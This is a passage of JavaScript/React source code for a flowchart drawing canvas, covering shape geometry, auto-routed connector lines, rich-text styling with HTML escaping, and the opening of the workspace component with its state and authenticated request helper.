    <KeepAlivePane active={viewMode === 'drawing'} baseClass="notebook-view">{drawingVisited && <DrawingWorkspace />}</KeepAlivePane>
  </div>
}

const FLOW_CANVAS_W = 2400
const FLOW_CANVAS_H = 1600
const FLOW_GRID = 24
const FLOW_CANVAS_MARGIN = 768
const FLOW_MIN_ZOOM = 0.35
const FLOW_MAX_ZOOM = 2.5
const DRAWING_BG = '#000000'
const DRAWING_DEFAULT_COLOR = '#ff3b3b'
const FLOW_BASIC_TOOLS = [
  ['select', '移动/拖动'],
  ['pen', '画笔'],
  ['eraser', '橡皮'],
  ['text', '文字'],
  ['edge', '自动连线'],
]
const FLOW_SHAPE_TOOLS = [
  ['node_rect', '流程框'],
  ['node_roundrect', '圆角框'],
  ['node_diamond', '判定菱形'],
  ['node_ellipse', '起止圆形'],
  ['node_database', '数据库'],
  ['node_parallelogram', '输入/输出'],
  ['node_hexagon', '网络节点'],
]
const FLOW_FONT_MIN = 10
const FLOW_FONT_MAX = 120
const FLOW_FONT_STEP = 2
const FLOW_TEXT_FONT_SIZE = 24
const FLOW_EDGE_FONT_SIZE = 14
const FLOW_FONT_OPTIONS = [10, 12, 14, 16, 18, 20, 22, 24, 26, 28, 30, 32, 36, 40, 48, 56, 64, 72, 80, 96, 120]
const FLOW_HIGHLIGHT_PRESETS = [
  { value: '', label: '无高亮' },
  { value: '#ffe066', label: '黄色高亮' },
  { value: '#86efac', label: '荧光绿高亮' },
  { value: '#67e8f9', label: '青色高亮' },
  { value: '#93c5fd', label: '蓝色高亮' },
  { value: '#f9a8d4', label: '粉色高亮' },
  { value: '#fdba74', label: '橙色高亮' },
  { value: '#c4b5fd', label: '紫色高亮' },
  { value: '#fca5a5', label: '红色高亮' },
]
const FLOW_HIGHLIGHT_ALIASES = {
  '#ffd54f': '#ffe066',
  '#ffff00': '#ffe066',
  '#ffeb3b': '#ffe066',
}
const flowNormalizeHighlight = (value) => {
  const low = String(value || '').trim().toLowerCase()
  if (!low) return ''
  if (FLOW_HIGHLIGHT_PRESETS.some(item => item.value === low)) return low
  return FLOW_HIGHLIGHT_ALIASES[low] || ''
}
const clampFlowFontSize = (value, fallback = FLOW_TEXT_FONT_SIZE) => {
  const parsed = Math.round(Number(value))
  if (!Number.isFinite(parsed)) return fallback
  return Math.max(FLOW_FONT_MIN, Math.min(FLOW_FONT_MAX, parsed))
}
const FLOW_SHAPES = {
  node_rect: { w: 192, h: 96, label: '流程', fontSize: 18 },
  node_roundrect: { w: 192, h: 96, label: '步骤', fontSize: 18 },
  node_diamond: { w: 192, h: 120, label: '判断', fontSize: 17 },
  node_ellipse: { w: 180, h: 96, label: '开始 / 结束', fontSize: 16 },
  node_database: { w: 180, h: 120, label: '数据库', fontSize: 17 },
  node_parallelogram: { w: 204, h: 96, label: '输入 / 输出', fontSize: 16 },
  node_hexagon: { w: 192, h: 104, label: '网络节点', fontSize: 17 },
}

const drawingUid = (prefix) => `${prefix}_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 7)}`
const drawingSnap = (value) => Math.round(Number(value || 0) / FLOW_GRID) * FLOW_GRID
const drawingClamp = (value, min, max) => Math.max(min, Math.min(max, value))
const drawingRgba = (hex, alpha = 1) => {
  const value = String(hex || '').replace('#', '')
  let r = 255
  let g = 59
  let b = 59
  if (value.length === 3) {
    r = parseInt(value[0] + value[0], 16)
    g = parseInt(value[1] + value[1], 16)
    b = parseInt(value[2] + value[2], 16)
  } else if (value.length === 6) {
    r = parseInt(value.slice(0, 2), 16)
    g = parseInt(value.slice(2, 4), 16)
    b = parseInt(value.slice(4, 6), 16)
  }
  if (![r, g, b].every(Number.isFinite)) return `rgba(255, 59, 59, ${alpha})`
  return `rgba(${r}, ${g}, ${b}, ${alpha})`
}
const createFlowScene = (width = FLOW_CANVAS_W, height = FLOW_CANVAS_H) => ({
  version: 1,
  canvas: { w: width, h: height },
  nodes: [],
  edges: [],
  strokes: [],
  futureTextFontSize: FLOW_TEXT_FONT_SIZE,
  futureTextFontEnabled: false,
  baseImage: '',
  baseImageX: 0,
  baseImageY: 0,
  baseImageW: width,
  baseImageH: height,
})
const normalizeFlowScene = (raw) => {
  const scene = raw && typeof raw === 'object' ? raw : {}
  const canvasW = Math.max(FLOW_GRID * 4, Number(scene.canvas?.w) || FLOW_CANVAS_W)
  const canvasH = Math.max(FLOW_GRID * 4, Number(scene.canvas?.h) || FLOW_CANVAS_H)
  return {
    version: 1,
    canvas: { w: canvasW, h: canvasH },
    nodes: Array.isArray(scene.nodes) ? scene.nodes.filter(node => node && typeof node === 'object' && node.id).map(node => ({
      ...node,
      id: String(node.id),
      type: String(node.type || 'node_rect'),
      x: Number(node.x) || 0,
      y: Number(node.y) || 0,
      w: Math.max(24, Number(node.w) || 192),
      h: Math.max(24, Number(node.h) || 96),
      text: String(node.text ?? ''),
      color: node.color || DRAWING_DEFAULT_COLOR,
      fontSize: clampFlowFontSize(node.fontSize, node.type === 'text' ? FLOW_TEXT_FONT_SIZE : 18),
      textColor: flowSafeColor(node.textColor, '') || undefined,
      richText: Array.isArray(node.richText) ? (flowCompactRichText(node.richText, String(node.text ?? '')) || undefined) : undefined,
    })) : [],
    edges: Array.isArray(scene.edges) ? scene.edges.filter(edge => edge && typeof edge === 'object' && edge.id && edge.from && edge.to).map(edge => ({
      ...edge,
      id: String(edge.id),
      from: String(edge.from),
      to: String(edge.to),
      label: String(edge.label ?? ''),
      color: edge.color || DRAWING_DEFAULT_COLOR,
      fontSize: clampFlowFontSize(edge.fontSize, FLOW_EDGE_FONT_SIZE),
      textColor: flowSafeColor(edge.textColor, '') || undefined,
      richText: Array.isArray(edge.richText) ? (flowCompactRichText(edge.richText, String(edge.label ?? '')) || undefined) : undefined,
    })) : [],
    strokes: Array.isArray(scene.strokes) ? scene.strokes.filter(stroke => stroke && Array.isArray(stroke.points)).map(stroke => ({
      ...stroke,
      color: stroke.color || DRAWING_DEFAULT_COLOR,
      width: Math.max(1, Number(stroke.width) || 4),
      points: stroke.points.filter(pt => Array.isArray(pt) && pt.length >= 2).map(pt => [Number(pt[0]) || 0, Number(pt[1]) || 0]),
    })) : [],
    futureTextFontSize: clampFlowFontSize(scene.futureTextFontSize, FLOW_TEXT_FONT_SIZE),
    futureTextFontEnabled: scene.futureTextFontEnabled === true,
    baseImage: typeof scene.baseImage === 'string' ? scene.baseImage : '',
    baseImageX: Number.isFinite(Number(scene.baseImageX)) ? Number(scene.baseImageX) : 0,
    baseImageY: Number.isFinite(Number(scene.baseImageY)) ? Number(scene.baseImageY) : 0,
    baseImageW: Number(scene.baseImageW) || canvasW,
    baseImageH: Number(scene.baseImageH) || canvasH,
  }
}
const drawingRoundRectPath = (ctx, x, y, w, h, radius) => {
  const r = Math.min(radius, w / 2, h / 2)
  ctx.beginPath()
  ctx.moveTo(x + r, y)
  ctx.lineTo(x + w - r, y)
  ctx.quadraticCurveTo(x + w, y, x + w, y + r)
  ctx.lineTo(x + w, y + h - r)
  ctx.quadraticCurveTo(x + w, y + h, x + w - r, y + h)
  ctx.lineTo(x + r, y + h)
  ctx.quadraticCurveTo(x, y + h, x, y + h - r)
  ctx.lineTo(x, y + r)
  ctx.quadraticCurveTo(x, y, x + r, y)
  ctx.closePath()
}
const traceFlowShape = (ctx, node) => {
  const { x, y, w, h, type } = node
  if (type === 'node_roundrect') {
    drawingRoundRectPath(ctx, x, y, w, h, 18)
    return
  }
  if (type === 'node_diamond') {
    ctx.beginPath()
    ctx.moveTo(x + w / 2, y)
    ctx.lineTo(x + w, y + h / 2)
    ctx.lineTo(x + w / 2, y + h)
    ctx.lineTo(x, y + h / 2)
    ctx.closePath()
    return
  }
  if (type === 'node_ellipse') {
    ctx.beginPath()
    ctx.ellipse(x + w / 2, y + h / 2, w / 2, h / 2, 0, 0, Math.PI * 2)
    return
  }
  if (type === 'node_database') {
    const ry = Math.min(18, h * 0.18)
    const cx = x + w / 2
    ctx.beginPath()
    ctx.moveTo(x, y + ry)
    ctx.lineTo(x, y + h - ry)
    ctx.ellipse(cx, y + h - ry, w / 2, ry, 0, Math.PI, 0, true)
    ctx.lineTo(x + w, y + ry)
    ctx.ellipse(cx, y + ry, w / 2, ry, 0, 0, Math.PI, true)
    ctx.closePath()
    return
  }
  if (type === 'node_parallelogram') {
    const offset = Math.min(24, w * 0.14)
    ctx.beginPath()
    ctx.moveTo(x + offset, y)
    ctx.lineTo(x + w, y)
    ctx.lineTo(x + w - offset, y + h)
    ctx.lineTo(x, y + h)
    ctx.closePath()
    return
  }
  if (type === 'node_hexagon') {
    const offset = Math.min(28, w * 0.16)
    ctx.beginPath()
    ctx.moveTo(x + offset, y)
    ctx.lineTo(x + w - offset, y)
    ctx.lineTo(x + w, y + h / 2)
    ctx.lineTo(x + w - offset, y + h)
    ctx.lineTo(x + offset, y + h)
    ctx.lineTo(x, y + h / 2)
    ctx.closePath()
    return
  }
  ctx.beginPath()
  ctx.rect(x, y, w, h)
}
const flowNodeCenter = (node) => ({ x: node.x + node.w / 2, y: node.y + node.h / 2 })
const flowSideAnchor = (node, side) => {
  if (side === 'top') return { x: node.x + node.w / 2, y: node.y }
  if (side === 'bottom') return { x: node.x + node.w / 2, y: node.y + node.h }
  if (side === 'left') return { x: node.x, y: node.y + node.h / 2 }
  return { x: node.x + node.w, y: node.y + node.h / 2 }
}
const flowNearestSide = (node, target) => {
  let best = 'left'
  let bestDistance = Infinity
  for (const side of ['left', 'right', 'top', 'bottom']) {
    const anchor = flowSideAnchor(node, side)
    const distance = Math.hypot(anchor.x - target.x, anchor.y - target.y)
    if (distance < bestDistance) {
      bestDistance = distance
      best = side
    }
  }
  return best
}
const flowDedupePoints = (points) => points.filter((point, index) => index === 0 || Math.hypot(point.x - points[index - 1].x, point.y - points[index - 1].y) > 0.5)
const flowOrthogonalPoints = (start, startSide, end, endSide) => {
  const startHorizontal = startSide === 'left' || startSide === 'right'
  const endHorizontal = endSide === 'left' || endSide === 'right'
  let points
  if (startHorizontal && endHorizontal) {
    const midX = (start.x + end.x) / 2
    points = [start, { x: midX, y: start.y }, { x: midX, y: end.y }, end]
  } else if (!startHorizontal && !endHorizontal) {
    const midY = (start.y + end.y) / 2
    points = [start, { x: start.x, y: midY }, { x: end.x, y: midY }, end]
  } else if (startHorizontal) {
    points = [start, { x: end.x, y: start.y }, end]
  } else {
    points = [start, { x: start.x, y: end.y }, end]
  }
  return flowDedupePoints(points)
}
const flowAutoSides = (from, to) => {
  const fromCenter = flowNodeCenter(from)
  const toCenter = flowNodeCenter(to)
  const dx = toCenter.x - fromCenter.x
  const dy = toCenter.y - fromCenter.y
  if (Math.abs(dx) >= Math.abs(dy)) {
    return { fromSide: dx >= 0 ? 'right' : 'left', toSide: dx >= 0 ? 'left' : 'right' }
  }
  return { fromSide: dy >= 0 ? 'bottom' : 'top', toSide: dy >= 0 ? 'top' : 'bottom' }
}
const flowEdgeGeometry = (edge, nodeMap) => {
  const from = nodeMap.get(edge.from)
  const to = nodeMap.get(edge.to)
  if (!from || !to) return null
  const fromSide = edge.fromSide || flowAutoSides(from, to).fromSide
  const start = flowSideAnchor(from, fromSide)
  const toSide = flowNearestSide(to, start)
  const end = flowSideAnchor(to, toSide)
  return { start, end, fromSide, toSide, points: flowOrthogonalPoints(start, fromSide, end, toSide) }
}
const flowPolylineMidpoint = (points) => {
  if (!points?.length) return { x: 0, y: 0 }
  let total = 0
  for (let i = 1; i < points.length; i += 1) total += Math.hypot(points[i].x - points[i - 1].x, points[i].y - points[i - 1].y)
  if (!total) return { ...points[0] }
  let remaining = total / 2
  for (let i = 1; i < points.length; i += 1) {
    const dx = points[i].x - points[i - 1].x
    const dy = points[i].y - points[i - 1].y
    const length = Math.hypot(dx, dy)
    if (remaining <= length) {
      const t = length ? remaining / length : 0
      return { x: points[i - 1].x + dx * t, y: points[i - 1].y + dy * t }
    }
    remaining -= length
  }
  return { ...points[points.length - 1] }
}
const flowPointSegmentDistance = (px, py, ax, ay, bx, by) => {
  const dx = bx - ax
  const dy = by - ay
  if (!dx && !dy) return Math.hypot(px - ax, py - ay)
  const t = Math.max(0, Math.min(1, ((px - ax) * dx + (py - ay) * dy) / (dx * dx + dy * dy)))
  return Math.hypot(px - (ax + dx * t), py - (ay + dy * t))
}
const flowWrapText = (ctx, text, maxWidth) => {
  const lines = []
  for (const paragraph of String(text || '').split('\n')) {
    if (!paragraph) { lines.push(''); continue }
    let line = ''
    for (const char of paragraph) {
      const test = line + char
      if (line && ctx.measureText(test).width > maxWidth) {
        lines.push(line)
        line = char
      } else {
        line = test
      }
    }
    if (line) lines.push(line)
  }
  return lines.length ? lines : ['']
}

const flowSafeColor = (value, fallback = '') => {
  const text = String(value || '').trim()
  if (/^#[0-9a-fA-F]{3,8}$/.test(text)) return text
  if (/^rgba?\([0-9.,%\s]+\)$/.test(text)) return text
  return fallback
}

const flowEscapeHtml = (value) => String(value ?? '')
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;')
  .replace(/"/g, '&quot;')
  .replace(/'/g, '&#39;')

const flowNormalizeRuns = (runs, fallbackText = '') => {
  const source = Array.isArray(runs) ? runs : []
  const out = []
  for (const raw of source) {
    if (!raw || typeof raw !== 'object') continue
    let text = String(raw.text ?? '')
    if (!text) continue
    text = text.replace(/\u00a0/g, ' ')
    const item = { text }
    if (raw.fontSize !== undefined && raw.fontSize !== null && Number.isFinite(Number(raw.fontSize))) {
      item.fontSize = clampFlowFontSize(raw.fontSize, FLOW_TEXT_FONT_SIZE)
    }
    const color = flowSafeColor(raw.color, '')
    if (color) item.color = color
    const background = flowNormalizeHighlight(raw.background)
    if (background) item.background = background
    const prev = out[out.length - 1]
    if (prev && prev.fontSize === item.fontSize && prev.color === item.color && prev.background === item.background) {
      prev.text += item.text
    } else {
      out.push(item)
    }
  }
  if (!out.length && fallbackText) return [{ text: String(fallbackText).replace(/\u00a0/g, ' ') }]
  return out
}

const flowRunsPlainText = (runs) => (Array.isArray(runs) ? runs : []).map(run => String(run?.text ?? '')).join('')

const flowRunsHaveStyles = (runs) => (Array.isArray(runs) ? runs : []).some(run => (
  run && (run.fontSize !== undefined || run.color || run.background)
))

const flowCompactRichText = (runs, plainText) => {
  const normalized = flowNormalizeRuns(runs, plainText)
  return flowRunsHaveStyles(normalized) ? normalized : null
}

const flowCommonHighlight = (runs) => {
  const normalized = flowNormalizeRuns(runs).filter(run => run.text)
  if (!normalized.length) return ''
  const first = flowNormalizeHighlight(normalized[0].background)
  return normalized.every(run => flowNormalizeHighlight(run.background) === first) ? first : ''
}

const flowNodeRuns = (node) => {
  if (node && Array.isArray(node.richText) && node.richText.length) return flowNormalizeRuns(node.richText, node.text || '')
  return flowNormalizeRuns([], node?.text || '')
}

const flowEdgeRuns = (edge) => {
  if (edge && Array.isArray(edge.richText) && edge.richText.length) return flowNormalizeRuns(edge.richText, edge.label || '')
  return flowNormalizeRuns([], edge?.label || '')
}

const flowRunsHtml = (runs, base = {}) => {
  const baseSize = clampFlowFontSize(base.fontSize, FLOW_TEXT_FONT_SIZE)
  const baseColor = flowSafeColor(base.color, DRAWING_DEFAULT_COLOR)
  return flowNormalizeRuns(runs).map(run => {
    const size = run.fontSize !== undefined ? clampFlowFontSize(run.fontSize, baseSize) : baseSize
    const color = flowSafeColor(run.color, baseColor)
    const background = flowNormalizeHighlight(run.background)
    const style = `font-size:${size}px;color:${color};${background ? `background:${background};border-radius:2px;` : ''}`
    return `<span data-flow-run="1" data-flow-size="${size}" data-flow-color="${flowEscapeHtml(color)}" data-flow-bg="${flowEscapeHtml(background)}" style="${flowEscapeHtml(style)}">${flowEscapeHtml(run.text)}</span>`
  }).join('')
}

const flowParseEditorRuns = (editor) => {
  if (!editor) return []
  const out = []
  const push = (text, style) => {
    if (!text) return
    const value = String(text).replace(/\u00a0/g, ' ')
    if (!value) return
    const item = { text: value }
    if (style.fontSize !== undefined && style.fontSize !== null && style.fontSize !== '') item.fontSize = clampFlowFontSize(style.fontSize, FLOW_TEXT_FONT_SIZE)
    const color = flowSafeColor(style.color, '')
    if (color) item.color = color
    const background = flowNormalizeHighlight(style.background)
    if (background) item.background = background
    const prev = out[out.length - 1]
    if (prev && prev.fontSize === item.fontSize && prev.color === item.color && prev.background === item.background) prev.text += item.text
    else out.push(item)
  }
  const walk = (node, style) => {
    if (!node) return
    if (node.nodeType === 3) { push(node.nodeValue || '', style); return }
    if (node.nodeType !== 1) return
    const tag = String(node.tagName || '').toLowerCase()
    if (tag === 'br') { push('\n', style); return }
    if (tag === 'div' || tag === 'p' || tag === 'li') {
      if (out.length && !flowRunsPlainText(out).endsWith('\n')) push('\n', style)
    }
    let nextStyle = style
    if (node.hasAttribute && node.hasAttribute('data-flow-run')) {
      nextStyle = {
        fontSize: node.getAttribute('data-flow-size'),
        color: node.getAttribute('data-flow-color'),
        background: node.getAttribute('data-flow-bg'),
      }
    }
    for (const child of Array.from(node.childNodes || [])) walk(child, nextStyle)
  }
  walk(editor, {})
  return flowNormalizeRuns(out, '')
}

const flowSelectionOffsets = (editor) => {
  if (!editor) return null
  const selection = window.getSelection()
  if (!selection || !selection.rangeCount) return null
  const range = selection.getRangeAt(0)
  if (!editor.contains(range.startContainer) || !editor.contains(range.endContainer)) return null
  const pre = document.createRange()
  pre.selectNodeContents(editor)
  pre.setEnd(range.startContainer, range.startOffset)
  const start = pre.toString().length
  pre.setEnd(range.endContainer, range.endOffset)
  const end = pre.toString().length
  return { start: Math.min(start, end), end: Math.max(start, end) }
}

const flowSetSelectionOffsets = (editor, start, end) => {
  if (!editor) return
  const walker = document.createTreeWalker(editor, NodeFilter.SHOW_TEXT)
  let position = 0
  let startNode = null
  let startOffset = 0
  let endNode = null
  let endOffset = 0
  let lastText = null
  let node = walker.nextNode()
  while (node) {
    const length = (node.nodeValue || '').length
    if (!startNode && start <= position + length) {
      startNode = node
      startOffset = Math.max(0, start - position)
    }
    if (!endNode && end <= position + length) {
      endNode = node
      endOffset = Math.max(0, end - position)
    }
    position += length
    lastText = node
    node = walker.nextNode()
  }
  const fallbackNode = lastText || editor
  const fallbackOffset = lastText ? (lastText.nodeValue || '').length : 0
  const range = document.createRange()
  range.setStart(startNode || fallbackNode, startNode ? startOffset : fallbackOffset)
  range.setEnd(endNode || fallbackNode, endNode ? endOffset : fallbackOffset)
  const selection = window.getSelection()
  if (!selection) return
  selection.removeAllRanges()
  selection.addRange(range)
}

const flowRunAtOffset = (runs, offset, base = {}) => {
  const normalized = flowNormalizeRuns(runs)
  const baseSize = clampFlowFontSize(base.fontSize, FLOW_TEXT_FONT_SIZE)
  const baseColor = flowSafeColor(base.color, DRAWING_DEFAULT_COLOR)
  if (!normalized.length) return { fontSize: baseSize, color: baseColor, background: '' }
  const total = flowRunsPlainText(normalized).length
  const target = Math.max(0, Math.min(Number(offset) || 0, Math.max(0, total - 1)))
  let cursor = 0
  for (const run of normalized) {
    const length = run.text.length
    if (target < cursor + length || cursor + length === total) {
      return {
        fontSize: run.fontSize !== undefined ? clampFlowFontSize(run.fontSize, baseSize) : baseSize,
        color: flowSafeColor(run.color, baseColor),
        background: flowNormalizeHighlight(run.background),
      }
    }
    cursor += length
  }
  return { fontSize: baseSize, color: baseColor, background: '' }
}

const flowRunsTextSlice = (runs, start, end) => {
  const normalized = flowNormalizeRuns(runs)
  const from = Math.max(0, Number(start) || 0)
  const to = Math.max(from, Number(end) || 0)
  let cursor = 0
  let out = ''
  for (const run of normalized) {
    const text = String(run.text || '')
    const runStart = cursor
    const runEnd = cursor + text.length
    cursor = runEnd
    if (runEnd <= from) continue
    if (runStart >= to) break
    out += text.slice(Math.max(0, from - runStart), Math.min(text.length, to - runStart))
  }
  return out
}

const flowBuildSelectionInfo = (runs, selection, base = {}) => {
  const normalized = flowNormalizeRuns(runs)
  const total = flowRunsPlainText(normalized).length
  const start = Math.max(0, Math.min(Number(selection?.start) || 0, total))
  const end = Math.max(start, Math.min(Number(selection?.end) || start, total))
  const style = flowRunAtOffset(normalized, start, base)
  return {
    start,
    end,
    length: end - start,
    text: flowRunsTextSlice(normalized, start, end),
    fontSize: style.fontSize,
    color: style.color,
    background: style.background,
  }
}

const flowInsertTextAtSelection = (editor, text) => {
  if (!editor) return
  const selection = window.getSelection()
  if (!selection || !selection.rangeCount) return
  const range = selection.getRangeAt(0)
  if (!editor.contains(range.commonAncestorContainer)) return
  range.deleteContents()
  const node = document.createTextNode(String(text || ''))
  range.insertNode(node)
  range.setStartAfter(node)
  range.collapse(true)
  selection.removeAllRanges()
  selection.addRange(range)
}

const flowColorInputValue = (value, fallback = '#ff3b3b') => {
  const text = String(value || '').trim()
  if (/^#[0-9a-fA-F]{6}$/.test(text)) return text.toLowerCase()
  if (/^#[0-9a-fA-F]{3}$/.test(text)) return ('#' + text.slice(1).split('').map(ch => ch + ch).join('')).toLowerCase()
  return fallback
}

const flowApplyRunsStyle = (runs, start, end, patch, whole = false) => {
  const normalized = flowNormalizeRuns(runs)
  const applyPatch = (run) => {
    const next = { ...run }
    for (const key of ['fontSize', 'color', 'background']) {
      if (!Object.prototype.hasOwnProperty.call(patch, key)) continue
      const value = patch[key]
      if (key === 'background') {
        const normalized = flowNormalizeHighlight(value)
        if (normalized) next.background = normalized
        else delete next.background
      } else if (value === null || value === undefined || value === '') {
        delete next[key]
      } else if (key === 'fontSize') {
        next.fontSize = clampFlowFontSize(value, next.fontSize || FLOW_TEXT_FONT_SIZE)
      } else {
        next[key] = flowSafeColor(value, '')
      }
    }
    return next
  }
  if (!normalized.length) return []
  if (whole) return flowNormalizeRuns(normalized.map(applyPatch))
  const from = Math.max(0, Math.min(Number(start) || 0, flowRunsPlainText(normalized).length))
  const to = Math.max(from, Math.min(Number(end) || 0, flowRunsPlainText(normalized).length))
  if (to <= from) return normalized
  const out = []
  let cursor = 0
  for (const run of normalized) {
    const length = run.text.length
    const runStart = cursor
    const runEnd = cursor + length
    cursor = runEnd
    if (runEnd <= from || runStart >= to) { out.push(run); continue }
    const localStart = Math.max(0, from - runStart)
    const localEnd = Math.min(length, to - runStart)
    if (localStart > 0) out.push({ ...run, text: run.text.slice(0, localStart) })
    out.push(applyPatch({ ...run, text: run.text.slice(localStart, localEnd) }))
    if (localEnd < length) out.push({ ...run, text: run.text.slice(localEnd) })
  }
  return flowNormalizeRuns(out)
}

const flowLayoutRichText = (ctx, runs, options = {}) => {
  const baseFontSize = clampFlowFontSize(options.baseFontSize, FLOW_TEXT_FONT_SIZE)
  const baseColor = flowSafeColor(options.baseColor, DRAWING_DEFAULT_COLOR)
  const wrap = Boolean(options.wrap)
  const maxWidth = Number(options.maxWidth) || Infinity
  const normalized = flowNormalizeRuns(runs)
  const items = normalized.length ? normalized : [{ text: '' }]
  const lines = []
  const newLine = () => ({ segments: [], width: 0, fontSize: baseFontSize, height: baseFontSize * (wrap ? 1.25 : 1.35) })
  let current = newLine()
  lines.push(current)
  const pushSegment = (line, text, style, width) => {
    if (!text) return
    const last = line.segments[line.segments.length - 1]
    if (last && last.fontSize === style.fontSize && last.color === style.color && last.background === style.background) {
      last.text += text
      last.width += width
    } else {
      line.segments.push({ text, fontSize: style.fontSize, color: style.color, background: style.background, width })
    }
    line.width += width
    line.fontSize = Math.max(line.fontSize, style.fontSize)
  }
  for (const run of items) {
    const style = {
      fontSize: run.fontSize !== undefined ? clampFlowFontSize(run.fontSize, baseFontSize) : baseFontSize,
      color: flowSafeColor(run.color, baseColor),
      background: flowNormalizeHighlight(run.background),
    }
    const paragraphs = String(run.text ?? '').split('\n')
    paragraphs.forEach((paragraph, index) => {
      if (index > 0) {
        current = newLine()
        lines.push(current)
      }
      if (!paragraph) return
      ctx.font = `${style.fontSize}px sans-serif`
      if (!wrap) {
        pushSegment(current, paragraph, style, ctx.measureText(paragraph).width)
        return
      }
      let chunk = ''
      let chunkWidth = 0
      for (const char of paragraph) {
        const width = ctx.measureText(char).width
        if (maxWidth !== Infinity && current.width + chunkWidth + width > maxWidth && current.width + chunkWidth > 0) {
          pushSegment(current, chunk, style, chunkWidth)
          chunk = ''
          chunkWidth = 0
          current = newLine()
          lines.push(current)
        }
        chunk += char
        chunkWidth += width
      }
      if (chunk) pushSegment(current, chunk, style, chunkWidth)
    })
  }
  const factor = wrap ? 1.25 : 1.35
  let height = 0
  for (const line of lines) {
    line.fontSize = Math.max(line.fontSize, 1)
    line.height = line.fontSize * factor
    height += line.height
  }
  return { lines, width: Math.max(0, ...lines.map(line => line.width)), height }
}

const flowDrawRichText = (ctx, layout, options = {}) => {
  if (!layout || !layout.lines) return
  const centerX = Number(options.centerX) || 0
  const startY = Number(options.startY) || 0
  const align = options.align || 'left'
  let lineTop = startY
  for (const line of layout.lines) {
    const startX = align === 'center' ? centerX - line.width / 2 : centerX
    const baselineY = lineTop + line.height / 2
    let cursorX = startX
    ctx.save()
    ctx.textAlign = 'left'
    ctx.textBaseline = 'middle'
    for (const segment of line.segments) {
      if (segment.background) {
        const highlightHeight = Math.max(segment.fontSize * 1.22, segment.fontSize + 4)
        ctx.fillStyle = segment.background
        ctx.fillRect(cursorX, baselineY - highlightHeight / 2, segment.width, highlightHeight)
      }
      cursorX += segment.width
    }
    cursorX = startX
    for (const segment of line.segments) {
      ctx.font = `${segment.fontSize}px sans-serif`
      ctx.fillStyle = segment.color
      ctx.fillText(segment.text, cursorX, baselineY)
      cursorX += segment.width
    }
    ctx.restore()
    lineTop += line.height
  }
}

function DrawingWorkspace() {
  const [confirm, confirmModal] = useConfirm()
  const [items, setItems] = useState([])
  const [selectedId, setSelectedId] = useState('')
  const [title, setTitle] = useState('')
  const [tool, setTool] = useState('select')
  const [color, setColor] = useState(DRAWING_DEFAULT_COLOR)
  const [brush, setBrush] = useState(4)
  const [fontSize, setFontSize] = useState(FLOW_TEXT_FONT_SIZE)
  const [futureFontSize, setFutureFontSize] = useState(FLOW_TEXT_FONT_SIZE)
  const [applyFutureFont, setApplyFutureFont] = useState(false)
  const [, forceFontUi] = useState(0)
  const [nodeText, setNodeText] = useState('')
  const [edgeLabel, setEdgeLabel] = useState('')
  const [dirty, setDirty] = useState(false)
  const [saving, setSaving] = useState(false)
  const [busy, setBusy] = useState(false)
  const [message, setMessage] = useState('')
  const [selection, setSelection] = useState(null)
  const [edgeStartId, setEdgeStartId] = useState('')
  const [inlineEdit, setInlineEdit] = useState(null)
  const [inlineSelectionInfo, setInlineSelectionInfo] = useState(null)
  const [highlightMenuOpen, setHighlightMenuOpen] = useState(false)
  const [zoom, setZoom] = useState(1)
  const [canvasSize, setCanvasSize] = useState({ w: FLOW_CANVAS_W, h: FLOW_CANVAS_H })
  const [, setHistoryTick] = useState(0)
  const canvasRef = useRef(null)
  const inlineEditorRef = useRef(null)
  const inlineCancelRef = useRef(false)
  const inlineRunsRef = useRef([])
  const inlineSelectionRef = useRef({ start: 0, end: 0 })
  const toolbarInteractionRef = useRef(false)
  const toolbarTimerRef = useRef(null)
  const highlightMenuRef = useRef(null)
  const toolRef = useRef('select')
  const canvasWrapRef = useRef(null)
  const selectedIdRef = useRef('')
  const titleRef = useRef('')
  const drawingImageRef = useRef('')
  const sceneRef = useRef(createFlowScene())
  const selectionRef = useRef(null)
  const edgeStartIdRef = useRef('')
  const baseImageObjRef = useRef(null)
  const gridCanvasRef = useRef(null)
  const hasChangesRef = useRef(false)
  const changeVersionRef = useRef(0)
  const savingRef = useRef(false)
  const dragRef = useRef({ active: false, id: '', offsetX: 0, offsetY: 0 })
  const currentStrokeRef = useRef(null)
  const eraserRef = useRef(false)
  const panningRef = useRef({ active: false, startX: 0, startY: 0, scrollLeft: 0, scrollTop: 0 })
  const connectRef = useRef({ active: false, fromId: '', fromSide: 'right', targetId: '', pointer: { x: 0, y: 0 } })
  const resizeRef = useRef({ active: false, id: '', startX: 0, startY: 0, w: 0, h: 0 })
  const historyRef = useRef({ past: [], future: [] })
  const eraserPushedRef = useRef(false)
  const zoomRef = useRef(1)
  const zoomAnchorRef = useRef(null)
  const canvasSizeRef = useRef({ w: FLOW_CANVAS_W, h: FLOW_CANVAS_H })
  const pendingViewShiftRef = useRef(null)
  toolRef.current = tool
  zoomRef.current = zoom
  canvasSizeRef.current = canvasSize

  const request = useCallback(async (url, options = {}) => {
    const res = await fetch(url, {
      ...options,
      headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '', ...(options.headers || {}) },
    })
    const data = await res.json().catch(() => ({}))
    if (res.status === 401) throw new Error('认证已失效：请返回连接页重新输入最新 Human Token')
    if (!res.ok || data.ok === false) throw new Error(data.error || `HTTP ${res.status}`)
    return data
  }, [])

  const ensureGridCanvas = useCallback(() => {
    if (gridCanvasRef.current) return gridCanvasRef.current
    const tile = document.createElement('canvas')
    tile.width = FLOW_GRID * 5
    tile.height = FLOW_GRID * 5
    const g = tile.getContext('2d')
    for (let row = 0; row < 5; row += 1) {
      for (let col = 0; col < 5; col += 1) {
        const x = 12 + col * FLOW_GRID
        const y = 12 + row * FLOW_GRID
        const major = col === 0 && row === 0
        g.fillStyle = major ? '#2b536d' : '#1a3144'
        g.beginPath()
        g.arc(x, y, major ? 1.9 : 1.15, 0, Math.PI * 2)
        g.fill()
      }
    }
    gridCanvasRef.current = tile
    return tile
  }, [])

  const renderScene = useCallback(() => {
    const canvas = canvasRef.current
    if (!canvas) return
    const ctx = canvas.getContext('2d')
    const scene = sceneRef.current
    const uiScale = 1 / (zoomRef.current || 1)
    ctx.save()
    ctx.setTransform(1, 0, 0, 1, 0, 0)
    const { w: canvasW, h: canvasH } = canvasSizeRef.current
    ctx.fillStyle = DRAWING_BG
    ctx.fillRect(0, 0, canvasW, canvasH)
    const base = baseImageObjRef.current
    if (base && base.complete && base.naturalWidth) {
      ctx.drawImage(
        base,
